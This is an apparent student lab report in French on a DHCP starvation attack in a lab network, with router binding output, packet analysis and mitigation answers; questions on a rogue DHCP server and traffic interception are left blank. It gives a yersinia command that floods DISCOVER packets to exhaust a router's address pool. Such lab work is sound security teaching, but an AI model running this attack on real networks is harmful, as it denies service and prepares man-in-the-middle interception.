## Schéma du réseau

<img width="866" height="527" alt="20250924_17h03m02s_grim" src="https://github.com/user-attachments/assets/02dc041e-00ee-41b6-8fb1-a33eca8954cd" />

## Fonctionnement



## Questions

> 1. Vérifiez la connectivité de RED-01.

```
root@RED-01:~# ping linux.org
PING linux.org (104.26.15.72) 56(84) bytes of data.
64 bytes from 104.26.15.72: icmp_seq=2 ttl=56 time=46.6 ms
64 bytes from 104.26.15.72: icmp_seq=3 ttl=56 time=44.7 ms
64 bytes from 104.26.15.72: icmp_seq=4 ttl=56 time=52.4 ms
64 bytes from 104.26.15.72: icmp_seq=5 ttl=56 time=41.0 ms
```

> 2. Affichez les réservations DHCP en cours avec la commande show ip dhcp binding.

```
RT-01#sh ip dhcp binding
Bindings from all pools not associated with VRF:
IP address          Client-ID/	 	    Lease expiration        Type
		    Hardware address/
		    User name
```

> 3. En utilisant yersinia (via le mode DHCP) réalisez une attaque de type DHCP Starvation.

Après avoir consulté la man page de `yersinia`, nous sélectionnons l'attaque correspondante, à savoir celle d'ID 1, qui enverra des requêtes DISCOVER, afin d'épuiser le pool d'adresses de RT-01.

```
root@RED-01:~# yersinia dhcp -attack 1 -interface eth0
<*> Starting DOS attack sending DISCOVER packet...
<*> Press any key to stop the attack <*>
```

Après avoir rapidement terminé le processus `yersinia` puis patienté une minute, nous pouvons observer que toutes les adresses du pool du serveur DHCP de RT-01 ont été attribuées : 

```
RT-01#sh ip dhcp binding
Bindings from all pools not associated with VRF:
IP address          Client-ID/	 	    Lease expiration        Type
		    Hardware address/
		    User name
10.1.0.51           bf0f.d43c.b9d5          Mar 01 2002 12:13 AM    Automatic
10.1.0.52           a005.f752.ed5a          Mar 01 2002 12:13 AM    Automatic
10.1.0.53           aa02.623c.fdb6          Mar 01 2002 12:13 AM    Automatic
10.1.0.54           5830.5327.cdb0          Mar 01 2002 12:13 AM    Automatic
10.1.0.55           90df.5844.4506          Mar 01 2002 12:13 AM    Automatic
...
10.1.0.95           e9a5.aa79.250e          Mar 01 2002 12:15 AM    Automatic
10.1.0.96           ec53.bb23.dbab          Mar 01 2002 12:15 AM    Automatic
10.1.0.97           280c.0860.23fe          Mar 01 2002 12:15 AM    Automatic
10.1.0.98           cbc4.2435.36fb          Mar 01 2002 12:15 AM    Automatic
10.1.0.99           9fbd.b202.de48          Mar 01 2002 12:15 AM    Automatic
```

> 4. Que pouvez-vous déduire de l'historique de l'usage processeur et d'une capture Wireshark ?

Pendant l'exécution de l'attaque, l'utilisation du processeur est passée d'environ 1% à plus de 60%. La capture Wireshark nous confirme que l'attaque est extrêmement intensive, avec plus de 1000 paquets émis par seconde.

> 5. Quel type de requête DHCP est utilisée ? Pourquoi ?

Les requêtes envoyées sont de type DISCOVER. Ils permettent de simuler un grand nombre de machines désirant obtenir une adresse IP, et ainsi d'épuiser le pool DHCP de RT-01, afin d'initialiser notre propre serveur DHCP malveillant sur le réseau.

<img width="981" height="256" alt="20250924_18h12m43s_grim" src="https://github.com/user-attachments/assets/c2d01613-0a56-4519-ada0-9bab71186c9b" />

> 6. Qu'est-ce qui différencie un paquet légitime d'un autre ?

Paquet malveillant (`yersinia`)            |  Paquet légitime (réel client)
:-------------------------:|:-------------------------:
<img width="454" height="327" alt="20250925_09h36m58s_grim" src="https://github.com/user-attachments/assets/f3a1d7e4-9b47-4a68-a940-bdcb3e9b100e" /> | <img width="522" height="647" alt="20250925_09h25m16s_grim" src="https://github.com/user-attachments/assets/76c9b212-f0ce-4f70-b5e5-44297094ea40" />

Plusieurs détails différencient les deux paquets. Le paquet légitime est envoyé en unicast, alors que le malveillant est un broadcast (logique si l'on veut drainer un maximum de serveurs DHCP). Le paquet légitime spécifie également beaucoup plus d'options, comme par exemple la liste des paramètres (Parameter Request List), le hostname, les identifiants du vendeur et du client, ...

> 7. Quel type d'attaque est réalisé ici ?

Le processus de drainer le pool DHCP du routeur empêche le réseau de fonctionner correctement, dans ce cas-ci, d'attribuer des adresses IP à de nouveaux clients. Il s'agit donc d'un déni de service (DoS).

> 8. Redémarrez PC-02. Que se passe-t-il ?



> 9. Comment se protéger ?

Le DHCP snooping peut être activé sur le switch via le `port-security`, et permet de réduire l'impact de cette attaque. Il inspectera les paquets DHCP et sera en mesure de dropper ceux qu'il considère malveillants (notamment sur base du débit).

> 10. Que se passe-t-il lorsque plusieurs serveurs DHCP sont présents dans un même sous-réseau ?

Il répondent tous aux DHCP DISCOVER, mais le client ne répondra qu'à une seule DHCP OFFER. De ce fait, il ne recevra alors qu'une seule adresse IP, même si plusieurs serveurs lui ont envoyé une OFFER.

> 11. Vérifiez la configuration du serveur ROGUE-01 afin que RED-01 intercepte le trafic.




> 12. Démarrer le serveur ROGUE-01




> 13. Redémarrez IT-01. Que se passe-t-il ? IT-01 a-t-il accès à Internet ? Pourquoi ?




> 14. Activez "IP forwarding" sur RED-01 et avec Wireshark interceptez le trafic de IT-01.




> 15. Quelle est l'utilité des différentes options de Yersinia (concernant l'attaque DHCP) ?




> 16. Capturez du trafic provenant de IT-01 depuis RED-01.




> 17. Quelles sont les limitations de cette technique ?




> 18. Quel type d'attaque est réalisé ici ?




> 19. Comment se protéger ?